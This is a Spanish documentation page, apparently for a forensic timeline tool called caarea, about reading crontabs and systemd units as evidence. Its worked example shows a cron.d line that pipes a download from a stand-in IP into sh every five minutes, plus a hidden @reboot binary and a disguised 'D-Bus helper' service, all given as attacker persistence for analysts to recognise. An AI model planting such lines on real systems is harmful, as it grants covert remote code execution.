---
layout: post
title: "Crontabs y unidades de systemd: lo que está configurado para ejecutarse"
date: 2026-12-20 10:00:00 +0100
category: artifacts
section: execution
order: 340
lang: es
ref: linux-cron-systemd-persistence
tags: [linux, cron, systemd, ejecucion, artefactos]
description: "Los ficheros crontab y las unidades service y timer de systemd como evidencia de ejecución: dónde están, qué significa cada línea, por qué la única hora es la última escritura del fichero y cómo los lee caarea."
comments: true
---

Una línea de crontab y un fichero de unidad de systemd son configuración. Cada uno ordena al sistema arrancar un comando a una hora dada, en el arranque o cuando se inicia un servicio. Responden a una pregunta: **qué comandos tiene este equipo configurados para ejecutarse solos, y con qué usuario**. No dicen que el comando se ejecutara. Dicen que está definido, y la última escritura del fichero dice cuándo se cambió la definición por última vez.

## Dónde está

| Qué | Ruta | Formato de línea |
|-----|------|------------------|
| Crontab del sistema | `/etc/crontab` | `minuto hora día mes día-semana usuario comando` |
| Crontabs adicionales | `/etc/cron.d/*` | El mismo, con el campo de usuario |
| Crontabs de usuario | `/var/spool/cron/crontabs/<usuario>` (Debian, Ubuntu), `/var/spool/cron/<usuario>` (familia RHEL), `/var/spool/cron/tabs/<usuario>` (SUSE) | `minuto hora día mes día-semana comando`. Sin campo de usuario: el usuario es el nombre del fichero |
| Unidades de systemd del administrador | `/etc/systemd/system/*.service`, `*.timer` | Secciones INI: `[Unit]`, `[Service]`, `[Timer]`, `[Install]` |
| Unidades de systemd de los paquetes | `/usr/lib/systemd/system/` (`/lib/systemd/system/` en Debian) | El mismo |
| Unidades de usuario de systemd | `~/.config/systemd/user/`, `/etc/systemd/user/`, `/usr/lib/systemd/user/` | El mismo |
| Marcas de los timers | `/var/lib/systemd/timers/stamp-<unidad>.timer` | Fichero vacío. systemd actualiza su fecha cuando se dispara un timer con `Persistent=true` |

## Qué registra

Una línea de crontab:

| Campo | Significado |
|-------|-------------|
| Cinco campos de tiempo | Minuto, hora, día del mes, mes, día de la semana. `*/5 * * * *` es cada cinco minutos |
| `@reboot`, `@daily`, `@hourly`... | Una sola palabra en lugar de los cinco campos |
| Usuario | Solo en `/etc/crontab` y `/etc/cron.d`: la cuenta con la que se ejecuta el comando |
| Comando | El resto de la línea, que se pasa a la shell |

Una unidad `.service`:

| Clave | Significado |
|-------|-------------|
| `ExecStart=` | El comando que ejecuta el servicio |
| `ExecStartPre=`, `ExecStartPost=` | Comandos que se ejecutan antes y después |
| `User=` | La cuenta. Si falta, un servicio del sistema se ejecuta como root |
| `Description=` | Texto libre elegido por quien escribió la unidad |

Una unidad `.timer` tiene `OnCalendar=`, `OnBootSec=` y claves similares que dicen cuándo, y `Unit=`, que dice qué unidad arrancar. Sin `Unit=` arranca el servicio del mismo nombre.

**La hora.** Ninguno de estos ficheros lleva una hora dentro. La única hora es la última escritura del fichero en el sistema de ficheros. Indica cuándo se escribió el contenido por última vez. En un fichero que viene dentro de un paquete, esa hora es la guardada en el paquete, anterior a la instalación.

## Qué se puede afirmar y qué no

Se puede afirmar:

- Que el equipo está configurado para ejecutar ese comando, con esa programación o ese disparador, con esa cuenta.
- Que la definición se escribió por última vez en la hora del fichero, si esa hora es de fiar.
- Con la marca de un timer: cuándo se disparó por última vez ese timer persistente.

No se puede afirmar:

- Que la tarea se ejecutó. Para eso, busca las líneas `CMD` de cron en syslog o en el journal, y los mensajes `Started` de systemd.
- Que una unidad está habilitada. Un fichero de unidad puede existir y estar deshabilitado.
- Quién creó el fichero. El fichero tiene dueño, no autor; los ficheros de `/etc/cron.d` son de root, los escriba quien los escriba mediante `sudo`.
Qué hace un atacante: añade una línea a un crontab que ya existe, deja un fichero en `/etc/cron.d` o crea un servicio con un nombre parecido a uno del sistema. La última escritura se puede fijar a cualquier valor con `touch`. Es posible encontrar una tarea nueva en un fichero cuya hora es de hace años.

## Un ejemplo resuelto

`/etc/cron.d/backup`, última escritura el 2026-12-02 a las 21:43:10 UTC:

```
SHELL=/bin/sh
*/5 * * * * root curl -s http://198.51.100.7/x | sh
```

`/var/spool/cron/crontabs/alice`, última escritura el 2026-12-02 a las 21:44:40 UTC:

```
@reboot /home/alice/.cache/.upd
```

`/etc/systemd/system/dbus-helper.service`, última escritura el 2026-12-02 a las 21:47:55 UTC:

```
[Unit]
Description=D-Bus helper

[Service]
ExecStart=/usr/local/bin/.dbus-helper --daemon
Restart=always

[Install]
WantedBy=multi-user.target
```

Las filas que escribe caarea:

```csv
"2026-12-02T21:43:10.655102Z","web01","linux:cron:scheduled_job",0,"live","root","","curl","crond","root","",0,"System Cron.d: curl -s http://198.51.100.7/x | sh (File: backup)","etc/cron.d/backup",,,,,
"2026-12-02T21:44:40.210934Z","web01","linux:cron:scheduled_job",0,"live","alice","","/home/alice/.cache/.upd","crond","alice","",0,"User Cron: /home/alice/.cache/.upd (Spool: alice)","var/spool/cron/crontabs/alice",,,,,
"2026-12-02T21:47:55.031877Z","web01","linux:systemd:service",0,"live","root","","/usr/local/bin/.dbus-helper","systemd","root","",0,"Systemd Unit: dbus-helper.service (Desc: D-Bus helper, Exec: /usr/local/bin/.dbus-helper --daemon)","etc/systemd/system/dbus-helper.service",,,,,
```

Cómo leerlas:

- Las tres horas son horas de fichero. Las 21:43:10 son el momento en que se escribió `/etc/cron.d/backup`, no una ejecución de `curl`. Las ejecuciones, cada cinco minutos, son las filas `linux:syslog:cron` o `linux:journal:cron`.
- La programación no está en la fila. `*/5 * * * *` y `@reboot` hay que leerlos en el fichero.
- `subject_username` es la cuenta con la que se ejecuta la tarea: el campo de usuario en `/etc/cron.d`, el nombre del fichero en el spool, `User=` en la unidad (root si falta).
- `processname` es la primera palabra del comando. En la primera fila es `curl`, y la línea envía su salida a `sh`. Lee `commandline`.
- La fila del servicio tiene un binario oculto bajo `/usr/local/bin` y una descripción que imita un componente del sistema. La descripción no demuestra nada: es texto tecleado por el autor de la unidad.

## Cómo lo lee caarea

| `artifact` | Fuente | Hora de la fila |
|------------|--------|-----------------|
| `linux:cron:scheduled_job` | `/etc/crontab`, ficheros de una carpeta `cron.d`, crontabs de usuario bajo `spool/cron` | Última escritura del fichero |
| `linux:systemd:service` | Ficheros `*.service` bajo una carpeta `systemd/system` o `systemd/user`. Una fila por cada línea `ExecStart=`, `ExecStartPre=` y `ExecStartPost=` | Última escritura del fichero |
| `linux:systemd:timer` | Unidades `*.timer` en las mismas carpetas. `processname` es la unidad que arranca y `commandline` la programación | Última escritura del fichero |
| `linux:systemd:timer_triggered` | `stamp-*.timer` | Fecha de la marca: la última vez que se disparó el timer |

En los crontabs se omiten las líneas de comentario y las líneas `SHELL=`, `PATH=`, `MAILTO=` y `HOME=`. Los ficheros cuyo nombre empieza por un punto se omiten. Se escribe una fila por cada línea de tarea, todas con la misma hora. Las claves `ExecStop=` y `ExecReload=` no se leen.

caarea se detiene aquí a propósito. Los demás sitios donde se le dice a un equipo Linux que ejecute algo (tareas de `at`, `rc.local`, `ld.so.preload`, perfiles de shell, autostart del escritorio, comandos forzados de SSH, reglas udev) son persistencia, y la persistencia es el trabajo de [faramir](/es/tools/faramir-persistence/), que los lee todos, vivos y borrados. caarea conserva los crontabs y las unidades porque sus filas quedan junto a las filas `CMD` de cron y `Started` de systemd que demuestran que la tarea se ejecutó.

```bash
caarea -d <carpeta> -o timeline.csv
```

El resto de fuentes y opciones está en [caarea: qué se ejecutó en esa máquina](/es/tools/caarea-execution/).

## Referencia rápida

| | |
|---|---|
| **Ubicación** | `/etc/crontab`, `/etc/cron.d/`, `/var/spool/cron/`; `/etc/systemd/system/`, `/usr/lib/systemd/system/`, `~/.config/systemd/user/` |
| **Responde a** | Qué comandos tiene el equipo configurados para ejecutarse, y con qué cuenta |
| **Hora** | Última escritura del fichero. Se puede cambiar con `touch` |
| **No registra** | Si la tarea se ejecutó, quién la creó, si una unidad está habilitada |
| **Confirma las ejecuciones con** | Líneas `CMD` de cron y mensajes `Started` de systemd en syslog o en el journal |
| **`artifact` en caarea** | `linux:cron:*`, `linux:systemd:*` |
